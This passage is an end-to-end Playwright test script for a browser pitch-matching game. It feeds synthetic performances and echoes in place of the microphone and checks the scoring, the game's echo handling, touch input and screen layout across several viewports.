#!/usr/bin/env node
// End-to-end checks: the built game (dist/zaxxatone.html) in headless Chromium.
//
// The "flights" play a whole song with a synthetic performance fed in where the
// microphone would be (optionally mixed with a delayed copy of the game's own sound,
// as a phone speaker next to its microphone would give) and check the score.
// The "flows" click through the screens: menu, touch play, keyboard, pause, a refused
// microphone, a real getUserMedia stream (Chromium's fake capture device) and how long
// the game holds on to it, Safari's rule about the audio session put in front of that stream, the ship's engines at set distances from the note, damaged
// and hostile things in the browser's storage, damaged MIDI files through the file
// picker, and the page's content security policy.
//
//   node tests/e2e/run.mjs                 everything
//   node tests/e2e/run.mjs in-tune echo    only the checks whose name contains a word
//   node tests/e2e/run.mjs --jobs 2        how many browsers at once (default 3)
//   node tests/e2e/run.mjs --shots         also save screenshots to .work/e2e/shots
//
// Needs Playwright with Chromium (or a browser named in ZAXXATONE_CHROMIUM). Songs run in real
// time, so the full set takes a few minutes.
import { createRequire } from 'node:module';
import { fileURLToPath, pathToFileURL } from 'node:url';
import path from 'node:path';
import fs from 'node:fs';
import http from 'node:http';
import { builtInSongs } from '../../src/songs.js';
import { encodeWav, renderTone } from '../../tools/signals.mjs';
import { midiToFreq, midiToName } from '../../src/pitch.js';
import { renderPerformance, toBase64 } from './perform.mjs';
import { writeMidi } from '../../tools/midifile.mjs';

const require = createRequire(import.meta.url);
let chromium;
try {
  ({ chromium } = require('playwright'));
} catch {
  console.error('Playwright is not installed, so the end-to-end checks cannot run.');
  process.exit(2);
}

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.resolve(here, '../..');
const pageUrl = pathToFileURL(path.join(root, 'dist/zaxxatone.html')).href;
const work = path.join(root, '.work/e2e');
fs.mkdirSync(path.join(work, 'shots'), { recursive: true });
if (!fs.existsSync(path.join(root, 'dist/zaxxatone.html'))) {
  console.error('dist/zaxxatone.html is missing: run `npm run build` first.');
  process.exit(2);
}

const args = process.argv.slice(2);
const jobs = args.includes('--jobs') ? Number(args[args.indexOf('--jobs') + 1]) || 3 : 3;
const wantShots = args.includes('--shots');
const words = args.filter((a, i) => !a.startsWith('--') && args[i - 1] !== '--jobs');

const songs = builtInSongs();
const songById = (id) => songs.find((s) => s.id === id);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const BASE_ARGS = ['--autoplay-policy=no-user-gesture-required'];
// ZAXXATONE_CHROMIUM names a Chromium (or Chrome) to drive instead of the one Playwright
// installs for itself: for a machine that has a browser already and may not fetch another.
const launch = (opts) => chromium.launch({ executablePath: process.env.ZAXXATONE_CHROMIUM || undefined, ...opts });

async function open({ viewport = { width: 640, height: 400 }, launchArgs = [], permissions, touch = false, init, reducedMotion } = {}) {
  const browser = await launch({ args: [...BASE_ARGS, ...launchArgs] });
  const context = await browser.newContext({ viewport, deviceScaleFactor: 1, hasTouch: touch, permissions, reducedMotion });
  const page = await context.newPage();
  for (const fn of [].concat(init || [])) await page.addInitScript(fn);
  const problems = [];
  page.on('console', (m) => {
    if (m.type() === 'error' || m.type() === 'warning') problems.push(`${m.type()}: ${m.text()}`);
  });
  page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
  await page.goto(pageUrl);
  await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
  return { browser, page, problems };
}

const state = (page) =>
  page.evaluate(() => {
    const g = window.__zx.game;
    const r = window.__zx.renderer;
    return { state: g.state, beat: g.beat, acc: g.accuracy, mode: g.mode, voiced: g.voiced, ship: g.shipMidi, touch: { ...g.touch }, glow: r.glow, sparks: r.sparks.n };
  });

async function waitDone(page, song, speed = 1) {
  const seconds = ((song.totalBeats + 12) * 60) / (song.bpm * speed) + 15;
  await page.waitForFunction(() => window.__zx.game.state === 'done', null, { timeout: seconds * 1000, polling: 200 });
  return page.evaluate(() => {
    const g = window.__zx.game;
    const r = g.results;
    const text = document.querySelector('#resultsBody').innerText;
    return {
      accuracy: r.accuracy,
      stars: r.stars,
      hit: r.hit,
      judged: r.judged,
      bestStreak: r.bestStreak,
      medianCents: r.medianCents,
      typicalCents: r.typicalCents,
      heard: r.heard,
      close: r.close,
      echo: r.echo,
      text,
      sheet: !document.querySelector('#results').hidden,
      lag: g.judgeLag(),
      fps: window.__fps ? window.__fps() : 0,
      // how often the guide notes were taken out of the sound, how the sound came in, and
      // the flight report as the player would copy it
      cleaned: { ...g.cleaned },
      sound: { ...g.sound },
      report: window.__zx.flightReportText(),
    };
  });
}

// ---- flights: a synthetic player through the microphone seam -------------------------

// f: { song, perf (options for renderPerformance, or null for a silent player),
//      echoGain, echoDelay, settings, delay }
async function fly(f) {
  const song = songById(f.song);
  const s = await open({ viewport: f.viewport });
  try {
    const { page } = s;
    const settings = { mode: 'mic', speed: 1, tol: 'normal', guide: 'ping', guideVol: 0.7, metronome: false, offsetMs: 0, ...(f.settings || {}) };
    const sampleRate = await page.evaluate(async (st) => {
      const zx = window.__zx;
      Object.assign(zx.settings, st);
      await zx.audio.unlock();
      let frames = 0;
      const t0 = performance.now();
      const tick = () => {
        frames++;
        requestAnimationFrame(tick);
      };
      requestAnimationFrame(tick);
      window.__fps = () => Math.round((frames * 1000) / (performance.now() - t0));
      return zx.audio.ctx.sampleRate;
    }, settings);

    // optionally add a tune from a MIDI file first, through the real file input
    let idInPage = song.id;
    if (f.importMidi) {
      await page.setInputFiles('#midiFile', { name: f.importMidi.name, mimeType: 'audio/midi', buffer: Buffer.from(f.importMidi.bytes) });
      await page.waitForFunction(() => !document.querySelector('#import').hidden, null, { timeout: 8000 });
      f.importSeen = await page.evaluate(() => ({
        name: document.querySelector('#importName').value,
        part: document.querySelector('#importPart').selectedOptions[0].textContent,
        parts: document.querySelector('#importPart').options.length,
        info: document.querySelector('#importInfo').textContent,
      }));
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `${f.name}-import.png`) });
      await page.click('#importAdd');
      idInPage = await page.evaluate(() => {
        const own = window.__zx.songs.filter((x) => x.custom);
        return own.length ? own[own.length - 1].id : null;
      });
      f.importSeen.card = await page.evaluate((id) => {
        const el = document.querySelector(`button.song[data-id="${id}"]`);
        return el ? el.innerText.replace(/\s+/g, ' ') : '';
      }, idInPage);
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `${f.name}-list.png`) });
    }

    let b64 = null;
    let lead = 0;
    if (f.perf) {
      const p = renderPerformance(song, { sampleRate, speed: settings.speed, ...f.perf });
      b64 = toBase64(p.samples);
      lead = p.lead;
    }
    await page.evaluate(
      async ({ id, b64, sampleRate, delay, echoGain, echoDelay }) => {
        const zx = window.__zx;
        let buffer = null;
        if (b64) {
          const bin = atob(b64);
          const bytes = new Uint8Array(bin.length);
          for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
          const data = new Float32Array(bytes.buffer);
          buffer = zx.audio.ctx.createBuffer(1, data.length, sampleRate);
          buffer.copyToChannel(data, 0);
        }
        zx.game.inject = { buffer, delay, echoGain, echoDelay };
        await zx.startSong(
          zx.songs.find((x) => x.id === id),
          'mic'
        );
      },
      { id: idInPage, b64, sampleRate, delay: (f.delay ?? 0.06) - lead, echoGain: f.echoGain ?? 0, echoDelay: f.echoDelay ?? 0.06 }
    );
    // how hard the ship's engines burn and how many sparks are in the air, ten times a second
    await page.evaluate(() => {
      const zx = window.__zx;
      const log = (window.__fx = []);
      setInterval(() => {
        if (zx.game.state === 'playing') log.push([zx.renderer.glow, zx.renderer.sparks.n]);
      }, 100);
    });
    if (wantShots && f.shotAt) {
      await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
      await sleep(f.shotAt * 1000);
      await page.screenshot({ path: path.join(work, 'shots', `${f.name}-flight.png`) });
    }
    const r = await waitDone(page, song, settings.speed);
    if (wantShots && f.shot) await page.screenshot({ path: path.join(work, 'shots', `${f.name}-results.png`) });
    r.fx = await page.evaluate(() => {
      const log = window.__fx || [];
      const n = log.length || 1;
      const sum = (k) => log.reduce((a, x) => a + x[k], 0);
      const top = (k) => log.reduce((a, x) => Math.max(a, x[k]), 0);
      return { samples: log.length, glow: sum(0) / n, sparks: sum(1) / n, topGlow: top(0), topSparks: top(1) };
    });
    r.problems = s.problems;
    r.imported = f.importSeen;
    return r;
  } finally {
    await s.browser.close();
  }
}

const JBC = 'jingle-bells-chorus';
const pct = (x) => `${Math.round(x * 100)}%`;
const within = (x, lo, hi) => x >= lo && x <= hi;
// how many analyses were looked at with the guide notes taken out of them, and how many of those were taken for playing
const cleanedNote = (r) => `looked at ${r.cleaned.tried}, took ${r.cleaned.used} as a whole and ${r.cleaned.upper} above the tones`;

// A MIDI file as found in the wild: the tune in one part among bass, chords and drums,
// played a little short of full length, and an octave higher than written.
function midiOf(id) {
  const s = songById(id);
  const lead = s.pickup > 0 ? s.beatsPerBar - s.pickup : 0;
  const tune = s.notes.map((n) => ({ midi: n.midi + 12, beat: n.beat, dur: n.dur * 0.88 }));
  const bass = [];
  const chords = [];
  for (let b = 0; b < s.totalBeats; b += s.beatsPerBar) {
    bass.push({ midi: 41, beat: b, dur: s.beatsPerBar * 0.9 });
    for (const m of [53, 57, 60]) chords.push({ midi: m, beat: b, dur: s.beatsPerBar * 0.9 });
  }
  return writeMidi({
    bpm: s.bpm,
    timeSig: [s.beatsPerBar, 4],
    offset: lead,
    runningStatus: true,
    offAsZeroVelocity: true,
    tracks: [
      { name: 'Acoustic Bass', channel: 1, notes: bass },
      { name: 'Piano', channel: 2, notes: chords },
      { name: 'Flute', channel: 0, notes: tune },
      { name: 'Drums', channel: 9, notes: bass.map((n) => ({ ...n, midi: 36 })) },
    ],
  });
}

// Each flight: [checks] is a list of [description, passed].
const FLIGHTS = [
  {
    name: 'imported-midi',
    song: 'deck-the-halls',
    importMidi: { name: 'deck_the_halls-arr.mid', bytes: midiOf('deck-the-halls') },
    perf: {},
    viewport: { width: 390, height: 844 },
    check: (r) => [
      ['the file name becomes the title', r.imported.name === 'deck the halls arr'],
      ['the flute is chosen out of three parts, drums left out', r.imported.parts === 3 && /^Flute/.test(r.imported.part)],
      ['the import sheet reports the tune', /68 notes/.test(r.imported.info) && /116 bpm/.test(r.imported.info)],
      ['the tune appears in the list', /deck the halls arr/.test(r.imported.card)],
      ['playing the original melody against the imported tune scores 90 % or more', r.accuracy >= 0.9],
    ],
  },
  {
    name: 'imported-midi-with-pickup',
    song: 'we-wish-you',
    importMidi: { name: 'We Wish You.mid', bytes: midiOf('we-wish-you') },
    perf: {},
    check: (r) => [
      ['a tune that starts on an upbeat lines up', r.accuracy >= 0.9],
      ['the import sheet reports the tune', /82 notes/.test(r.imported.info)],
    ],
  },
  {
    name: 'in-tune',
    song: JBC,
    perf: {},
    shot: true,
    check: (r) => [
      ['scores 90 % or more', r.accuracy >= 0.9],
      ['three stars', r.stars === 3],
      ['centred within 10 cents', Math.abs(r.medianCents) <= 10],
      ['no echo reported', r.echo.state === 'clean'],
      ['says well centred', /Well centred/.test(r.text)],
      ['the engines burn close to full throughout, with plenty of sparks', r.fx.glow >= 0.85 && r.fx.sparks >= 55],
    ],
  },
  { name: 'in-tune-joy-to-the-world', song: 'joy-to-the-world', perf: {}, check: (r) => [['scores 85 % or more (fast notes)', r.accuracy >= 0.85]] },
  { name: 'in-tune-silent-night', song: 'silent-night', perf: {}, check: (r) => [['scores 90 % or more (wide range)', r.accuracy >= 0.9]] },
  { name: 'in-tune-jingle-bells-low', song: 'jingle-bells', perf: {}, check: (r) => [['scores 90 % or more (down to G3)', r.accuracy >= 0.9]] },
  {
    name: 'flat-30',
    song: JBC,
    perf: { cents: -30 },
    viewport: { width: 844, height: 390 },
    shot: true,
    check: (r) => [
      ['still passes at Standard (±45)', r.accuracy >= 0.8],
      ['measured 22 to 38 cents flat', within(r.medianCents, -38, -22)],
      ['tells the player they are flat', /cents flat/.test(r.text)],
      ['the engines burn lower than for a centred player', within(r.fx.glow, 0.6, 0.85) && within(r.fx.sparks, 30, 60)],
    ],
  },
  {
    name: 'flat-60',
    song: JBC,
    perf: { cents: -60 },
    check: (r) => [
      ['scores under 15 %', r.accuracy <= 0.15],
      ['measured 52 to 68 cents flat', within(r.medianCents, -68, -52)],
      ['tells the player they are flat', /cents flat/.test(r.text)],
      ['the engines burn low, with few sparks', within(r.fx.glow, 0.3, 0.55) && within(r.fx.sparks, 8, 30)],
    ],
  },
  {
    name: 'sharp-60',
    song: JBC,
    perf: { cents: 60 },
    check: (r) => [
      ['scores under 15 %', r.accuracy <= 0.15],
      ['measured 52 to 68 cents sharp', within(r.medianCents, 52, 68)],
      ['tells the player they are sharp', /cents sharp/.test(r.text)],
    ],
  },
  {
    name: 'strict-flat-30',
    song: JBC,
    perf: { cents: -30 },
    settings: { tol: 'tight' },
    check: (r) => [['fails at Strict (±25)', r.accuracy <= 0.25]],
  },
  { name: 'octave-up', song: JBC, perf: { semis: 12 }, check: (r) => [['an octave higher still scores 85 % or more', r.accuracy >= 0.85]] },
  { name: 'octave-down', song: JBC, perf: { semis: -12 }, check: (r) => [['an octave lower still scores 85 % or more', r.accuracy >= 0.85]] },
  {
    name: 'wrong-notes',
    song: JBC,
    perf: { semis: 3 },
    check: (r) => [
      ['scores under 5 %', r.accuracy <= 0.05],
      ['heard, but not close', r.heard === true && r.close === false],
      ['says it was far from the tune', /more than a semitone/.test(r.text)],
      ['the engines only glimmer', r.fx.glow > 0 && r.fx.glow <= 0.15 && r.fx.sparks <= 4],
    ],
  },
  {
    name: 'silent',
    song: JBC,
    perf: null,
    check: (r) => [
      ['scores zero', r.accuracy === 0],
      ['nothing heard', r.heard === false],
      ['no echo reported', r.echo.state === 'clean'],
      ['says nothing was heard', /No notes were heard/.test(r.text)],
      ['the engines stay out and throw no sparks', r.fx.topGlow === 0 && r.fx.topSparks === 0],
    ],
  },
  {
    name: 'echo-only',
    song: JBC,
    perf: null,
    echoGain: 0.5,
    check: (r) => [
      ['the game does not score its own sound', r.accuracy <= 0.03],
      ['echo detected', r.echo.state === 'echo'],
      ['echo delay measured near 60 ms', within(r.echo.delay, 0.03, 0.11)],
      ['the engines do not light for the game\'s own sound', r.fx.glow <= 0.02 && r.fx.sparks <= 1.5],
      ['nothing is taken for playing with the guide notes taken out', r.cleaned.used + r.cleaned.upper === 0, cleanedNote(r)],
    ],
  },
  {
    name: 'echo-only-loud',
    song: JBC,
    perf: null,
    echoGain: 1.5,
    echoDelay: 0.12,
    check: (r) => [
      ['the game does not score its own sound', r.accuracy <= 0.03],
      ['echo delay measured near 120 ms', within(r.echo.delay, 0.09, 0.17)],
      ['the engines do not light for the game\'s own sound', r.fx.glow <= 0.02 && r.fx.sparks <= 1.5],
      ['nothing is taken for playing with the guide notes taken out', r.cleaned.used + r.cleaned.upper === 0, cleanedNote(r)],
    ],
  },
  {
    name: 'echo-only-metronome',
    song: JBC,
    perf: null,
    echoGain: 0.5,
    settings: { metronome: true },
    check: (r) => [
      ['clicks and pings together are not scored', r.accuracy <= 0.03],
      ['nothing is taken for playing with the guide notes taken out', r.cleaned.used + r.cleaned.upper === 0, cleanedNote(r)],
    ],
  },
  {
    name: 'echo-only-sustained-guide',
    song: JBC,
    perf: null,
    echoGain: 0.5,
    settings: { guide: 'hold' },
    check: (r) => [
      ['falls back to pings', r.echo.switchedGuide === true],
      ['the game does not score its own sound', r.accuracy <= 0.05],
    ],
  },
  {
    name: 'echo-and-player',
    song: JBC,
    perf: {},
    echoGain: 0.5,
    check: (r) => [
      ['echo detected', r.echo.state === 'echo'],
      ['the player still scores 85 % or more', r.accuracy >= 0.85],
      ['the engines answer the player', r.fx.glow >= 0.85],
    ],
  },
  {
    name: 'echo-and-flat-player',
    song: JBC,
    perf: { cents: -60 },
    echoGain: 0.5,
    check: (r) => [['the in-tune echo does not rescue a flat player', r.accuracy <= 0.2]],
  },
  {
    // Speakers several times louder in the microphone than the instrument, as a tablet's
    // are in its own microphones, and a tune with runs of short notes: the player is found
    // under the guide notes, which are taken out of the sound (src/notch.js).
    name: 'loud-echo-and-player',
    song: 'joy-to-the-world',
    perf: {},
    echoGain: 3,
    check: (r) => [
      ['echo detected', r.echo.state === 'echo'],
      ['the player scores 85 % or more (fast notes)', r.accuracy >= 0.85],
      ['analyses are taken with the guide notes taken out of the sound', r.cleaned.used + r.cleaned.upper >= 100, cleanedNote(r)],
      ['the flight report says so', /guide notes taken out of the sound: looked at \d+ analyses that way; took \d+ as a whole/.test(r.report)],
      ['the flight report says how the sound came in', /sound: \d+ of \d+ analyses saw the same sound as the one before/.test(r.report)],
      ['all of the sound was seen', r.sound.reads > 100 && r.sound.sum >= 0.97 * r.sound.time],
    ],
  },
  {
    name: 'loud-echo-only',
    song: 'joy-to-the-world',
    perf: null,
    echoGain: 3,
    check: (r) => [
      ['the game does not score its own sound', r.accuracy <= 0.03],
      ['the guide notes were looked at with themselves taken out', r.cleaned.tried >= 100, cleanedNote(r)],
      ['and nothing of what was left was taken for playing', r.cleaned.used + r.cleaned.upper === 0, cleanedNote(r)],
      ['the engines do not light for the game\'s own sound', r.fx.glow <= 0.02 && r.fx.sparks <= 1.5],
    ],
  },
  {
    name: 'sustained-guide-headphones',
    song: JBC,
    perf: {},
    settings: { guide: 'hold' },
    check: (r) => [
      ['guide stays sustained', !r.echo.switchedGuide],
      ['scores 90 % or more', r.accuracy >= 0.9],
    ],
  },
  {
    name: 'sloppy-player',
    song: JBC,
    perf: { jitter: 55, glideTau: 0.04, vibrato: 18 },
    viewport: { width: 390, height: 844 },
    shot: true,
    shotAt: 9.2,
    check: (r) => [
      ['a player who wanders up to 55 cents either way gets a middling score', within(r.accuracy, 0.45, 0.93)],
      ['and is not called flat or sharp overall', Math.abs(r.medianCents) <= 15],
    ],
  },
  { name: 'late-player-120ms', song: JBC, perf: { late: 0.12 }, check: (r) => [['a player 120 ms behind the beat still scores 80 % or more', r.accuracy >= 0.8]] },
  {
    name: 'wandering-player',
    song: 'silent-night',
    perf: { jitter: 80, glideTau: 0.05, vibrato: 15 },
    viewport: { width: 1280, height: 800 },
    shot: true,
    shotAt: 9.2,
    check: (r) => [['a player who wanders up to 80 cents either way scores between 30 % and 85 %', within(r.accuracy, 0.3, 0.85)]],
  },
  { name: 'quiet-microphone', song: JBC, perf: { amp: 0.009, noise: 0.0004 }, check: (r) => [['a faint signal in a quiet room still scores 85 % or more', r.accuracy >= 0.85]] },
  { name: 'noisy-room', song: JBC, perf: { amp: 0.12, noise: 0.012 }, check: (r) => [['scores 85 % or more over background noise', r.accuracy >= 0.85]] },
  { name: 'slow-60', song: JBC, perf: {}, settings: { speed: 0.6 }, check: (r) => [['scores 90 % or more at 60 % speed', r.accuracy >= 0.9]] },
  {
    name: 'eager-player-with-echo',
    song: JBC,
    perf: { countInHold: 2.5 },
    echoGain: 0.5,
    check: (r) => [['playing through the count-in still scores 80 % or more', r.accuracy >= 0.8]],
  },
];

// ---- flows: clicking through the screens ----------------------------------------------

const VIEWPORTS = [
  ['small-phone', 360, 640],
  ['phone', 390, 844],
  ['phone-landscape', 844, 390],
  ['tablet', 820, 1180],
  ['laptop', 1280, 800],
];

async function flowMenu() {
  const out = [];
  for (const [tag, width, height] of VIEWPORTS) {
    const s = await open({ viewport: { width, height }, touch: width < 900 });
    try {
      const m = await s.page.evaluate(() => {
        const vw = window.innerWidth;
        const buttons = [...document.querySelectorAll('#menu button, #menu input')].filter((b) => b.offsetParent !== null);
        const off = buttons.filter((b) => {
          const r = b.getBoundingClientRect();
          return r.left < -1 || r.right > vw + 1;
        }).length;
        const small = [...document.querySelectorAll('#menu button')].filter((b) => {
          const r = b.getBoundingClientRect();
          return b.offsetParent !== null && (r.height < 40 || r.width < 40);
        }).length;
        const cv = document.querySelector('#stage').getBoundingClientRect();
        return {
          songs: document.querySelectorAll('button.song').length,
          modes: document.querySelectorAll('#modes button').length,
          overflowX: document.documentElement.scrollWidth - vw,
          off,
          small,
          canvas: [Math.round(cv.width), Math.round(cv.height)],
          vw,
          vh: window.innerHeight,
        };
      });
      if (wantShots) await s.page.screenshot({ path: path.join(work, 'shots', `menu-${tag}.png`) });
      out.push([`${tag}: lists all ${songs.length} songs`, m.songs === songs.length, `${m.songs}`]);
      out.push([`${tag}: three ways to play`, m.modes === 3, `${m.modes}`]);
      out.push([`${tag}: nothing wider than the screen`, m.overflowX <= 0 && m.off === 0, `overflow ${m.overflowX}px, ${m.off} off-screen`]);
      out.push([`${tag}: buttons at least 40 px`, m.small === 0, `${m.small} small`]);
      out.push([`${tag}: scene fills the screen`, m.canvas[0] === m.vw && m.canvas[1] === m.vh, m.canvas.join('×')]);
      out.push([`${tag}: no console errors`, s.problems.length === 0, s.problems.join(' | ')]);
    } finally {
      await s.browser.close();
    }
  }
  return out;
}

// A finger made up in the page: the touch event a phone would send for it, with the list of
// the fingers on the screen that the test says there are. down: [id, x, y] for each of them,
// as they stand after the event. Returns whether the page refused the event's default action
// (which is what keeps a phone's browser from scrolling, zooming or swiping to another page).
const fakeTouch = (page, type, [id, x, y], down) =>
  page.evaluate(
    ([type, id, x, y, down]) => {
      const canvas = document.querySelector('#stage');
      const mk = (i, px, py) => new Touch({ identifier: i, target: canvas, clientX: px, clientY: py });
      const touches = down.map(([i, px, py]) => mk(i, px, py));
      const ev = new TouchEvent(type, { touches, targetTouches: touches, changedTouches: [mk(id, x, y)], bubbles: true, cancelable: true });
      canvas.dispatchEvent(ev);
      return ev.defaultPrevented;
    },
    [type, id, x, y, down],
  );

// Fly a song with the real mouse: press, then slide to each note as it comes.
async function flowTouch() {
  const song = songById(JBC);
  const s = await open({ viewport: { width: 900, height: 600 } });
  const out = [];
  try {
    const { page } = s;
    await page.click('#modes button[data-mode="touch"]');
    await page.click(`button.song[data-id="${song.id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'countin');
    const ys = await page.evaluate((midis) => {
      const r = window.__zx.renderer;
      const h = window.innerHeight;
      const map = {};
      for (const m of midis) {
        let best = 0;
        let err = 1e9;
        for (let y = 0; y <= h; y += 0.5) {
          const e = Math.abs(r.pitchAt(y) - m);
          if (e < err) {
            err = e;
            best = y;
          }
        }
        map[m] = best;
      }
      return map;
    }, [...new Set(song.notes.map((n) => n.midi))]);
    const spb = 60 / song.bpm;
    let cur = -1;
    let down = false;
    const x = 450;
    for (;;) {
      const st = await state(page);
      if (st.state === 'done') break;
      if (st.state === 'playing' || st.beat > -0.3) {
        const b = st.beat + 0.03 / spb;
        const i = song.notes.findIndex((n) => b >= n.beat && b < n.beat + n.dur);
        const idx = i < 0 ? 0 : i;
        if (idx !== cur) {
          cur = idx;
          await page.mouse.move(x, ys[song.notes[idx].midi]);
          if (!down) {
            await page.mouse.down();
            down = true;
          }
        }
      }
      await sleep(12);
    }
    await page.mouse.up();
    const r = await waitDone(page, song);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'touch-results.png') });
    out.push(['touch: sliding to each note scores 85 % or more', r.accuracy >= 0.85, pct(r.accuracy)]);
    out.push(['touch: results sheet is shown', r.sheet, '']);
    // back to the list, and the best score is on the card
    await page.click('#btnSongs');
    const card = await page.evaluate((id) => document.querySelector(`button.song[data-id="${id}"]`).innerText, song.id);
    out.push(['touch: best score appears on the song card', /\d+\s*%/.test(card), card.replace(/\s+/g, ' ')]);
    out.push(['touch: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// The pitch strip: there whenever a song is being flown, as long as the screen allows, and in
// Touch mode the thing to press and slide on.
async function flowStrip() {
  const out = [];
  const song = songById(JBC);
  const pitches = [...new Set(song.notes.map((n) => n.midi))].sort((a, b) => a - b);
  const look = (page) =>
    page.evaluate(() => {
      const z = window.__zx;
      const r = z.renderer;
      const d = r.dpr;
      const s = r.strip;
      const m = r._meterBox();
      return {
        rect: r.stripRect(),
        lo: s.lo,
        hi: s.hi,
        named: s.marks.filter((k) => k.name).map((k) => k.midi),
        at: r.stripAt,
        top: r.top / d,
        bottomEdge: (r.H - r.bottom) / d,
        meter: { x: m.x / d, y: m.y / d, w: m.w / d, h: m.h / d },
        vw: window.innerWidth,
        vh: window.innerHeight,
        shipSemi: r.semi / d,
        semi: s.semi / d,
        ship: z.game.shipMidi,
        voiced: z.game.voiced,
        touch: { ...z.game.touch },
        yOf: Object.fromEntries(s.marks.map((k) => [k.midi, (s.y + (s.hi + 0.5 - k.midi) * s.semi) / d])),
      };
    });
  // The colour of the canvas in the middle of the marker, with the colour the marker has at
  // that moment. Asked once a page: a canvas that is read back again and again makes Chromium
  // warn in the console.
  const pixelAtMarker = (page) =>
    page.evaluate(() => {
      const r = window.__zx.renderer;
      const at = r.stripAt;
      if (!at || !r.strip) return null;
      const px = Math.round(r.strip.x + r.strip.w / 2);
      const py = Math.round(at.y * r.dpr);
      return { seen: [...r.ctx.getImageData(px, py, 1, 1).data].slice(0, 3), color: at.color };
    });
  const rgb = (hex) => [1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16));
  const near = (a, b) => !!a && !!b && a.every((v, i) => Math.abs(v - b[i]) <= 48);
  const apart = (a, b) => a.x + a.w <= b.x || b.x + b.w <= a.x || a.y + a.h <= b.y || b.y + b.h <= a.y;
  // the room the strip has: from under the bar at the top to the bottom of the screen, or to
  // the tuning meter where that reaches across to the strip's edge
  const room = (v, r) => {
    const beside = r.x + r.w + 8 <= v.meter.x || r.x >= v.meter.x + v.meter.w + 8;
    return (beside ? v.bottomEdge : v.meter.y - 8) - (v.top + 8);
  };

  for (const [tag, width, height, side] of [
    ['small phone', 360, 640, 'left'],
    ['phone on its side', 844, 390, 'right'],
    ['laptop', 1280, 800, 'left'],
  ]) {
    const s = await open({ viewport: { width, height }, touch: width < 900 });
    try {
      const { page } = s;
      if (side === 'right') {
        await page.click('#options summary');
        await page.click('[data-opt="strip"][data-val="right"]');
      }
      await page.click('#modes button[data-mode="touch"]');
      await page.click(`button.song[data-id="${song.id}"]`);
      await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
      let v = await look(page);
      const r = v.rect || { x: -1, y: -1, w: 0, h: 0 };
      out.push([`strip, ${tag}: it is there, a finger wide, at the ${side} edge`, r.w >= 40 && r.h >= 120 && (side === 'left' ? r.x >= 0 && r.x <= 12 : r.x + r.w <= v.vw && r.x + r.w >= v.vw - 12), JSON.stringify(v.rect)]);
      out.push([`strip, ${tag}: clear of the bar at the top and of the tuning meter, and on the screen`, r.y >= v.top && r.y + r.h <= v.bottomEdge + 0.5 && r.y + r.h <= v.vh && apart(r, v.meter), `${r.y} to ${r.y + r.h}, bar to ${v.top}, meter ${JSON.stringify(v.meter)}`]);
      const have = room(v, r);
      out.push([
        `strip, ${tag}: it is as long as the screen allows, or a finger-width to the semitone`,
        (Math.abs(r.h - have) <= 2 || Math.abs(v.semi - 56) < 0.01) && r.h <= have + 1,
        `${r.h.toFixed(0)} px of ${have.toFixed(0)}, ${v.semi.toFixed(1)} px a semitone`,
      ]);
      out.push([`strip, ${tag}: a semitone is taller on it than in the ship's flight`, v.semi > v.shipSemi, `${v.semi.toFixed(1)} against ${v.shipSemi.toFixed(1)} px`]);
      out.push([`strip, ${tag}: it runs past the song's lowest and highest notes`, v.lo < pitches[0] && v.hi > pitches[pitches.length - 1], `${v.lo} to ${v.hi}`]);
      out.push([`strip, ${tag}: the song's lowest and highest notes are named on it`, v.named.includes(pitches[0]) && v.named.includes(pitches[pitches.length - 1]), v.named.join(' ')]);

      // press on the strip where a note of the song is marked
      const x = r.x + r.w / 2;
      const note = pitches[1];
      await page.mouse.move(x, v.yOf[note]);
      await page.mouse.down();
      await sleep(300);
      v = await look(page);
      out.push([`strip, ${tag}: pressing a mark plays that note`, v.touch.on && Math.abs(v.touch.midi - note) < 0.08, `${v.touch.midi.toFixed(3)} for ${note}`]);
      out.push([
        `strip, ${tag}: the marker stands at the pitch being played, and names it`,
        !!v.at && v.at.live && v.at.over === 0 && Math.abs(v.at.midi - note) < 0.08 && Math.abs(v.at.y - v.yOf[note]) < 1.5 && v.at.name === midiToName(note),
        JSON.stringify(v.at),
      ]);
      const pixel = await pixelAtMarker(page);
      out.push([`strip, ${tag}: what is drawn there is the marker`, !!pixel && near(pixel.seen, rgb(pixel.color)), pixel ? `${pixel.seen} for ${pixel.color}` : 'no marker']);
      await page.waitForFunction((want) => Math.abs(window.__zx.game.shipMidi - want) < 0.15, note, { timeout: 3000 }).catch(() => {});
      v = await look(page);
      out.push([`strip, ${tag}: and the ship flies at that pitch`, Math.abs(v.ship - note) < 0.15, `${v.ship.toFixed(3)} for ${note}`]);

      // a second press, while the first is down, takes the note; when it lifts, the first has
      // it back. (The first is the mouse; the second a finger, by touch events where the
      // browser has them and by pointer events where it has not.)
      const top = pitches[pitches.length - 1];
      const byTouch = await page.evaluate(() => 'ontouchstart' in window);
      const second = (kind, y) =>
        byTouch
          ? fakeTouch(page, { down: 'touchstart', move: 'touchmove', up: 'touchend' }[kind], [77, x + 60, y], kind === 'up' ? [] : [[77, x + 60, y]])
          : page.evaluate(
              ([type, buttons, x, y]) =>
                document.querySelector('#stage').dispatchEvent(new PointerEvent(type, { pointerId: 77, pointerType: 'touch', buttons, clientX: x, clientY: y, bubbles: true, cancelable: true })),
              [{ down: 'pointerdown', move: 'pointermove', up: 'pointerup' }[kind], kind === 'up' ? 0 : 1, x + 60, y],
            );
      await second('down', v.yOf[top]);
      let w = await look(page);
      const took = w.touch.on && Math.abs(w.touch.midi - top) < 0.08;
      await second('move', v.yOf[top - 1]);
      w = await look(page);
      const slid = w.touch.on && Math.abs(w.touch.midi - (top - 1)) < 0.08;
      await second('up', v.yOf[top - 1]);
      w = await look(page);
      out.push([
        `strip, ${tag}: a second finger takes the note and slides it; when it lifts, the first press has the note back (${byTouch ? 'touch' : 'pointer'} events)`,
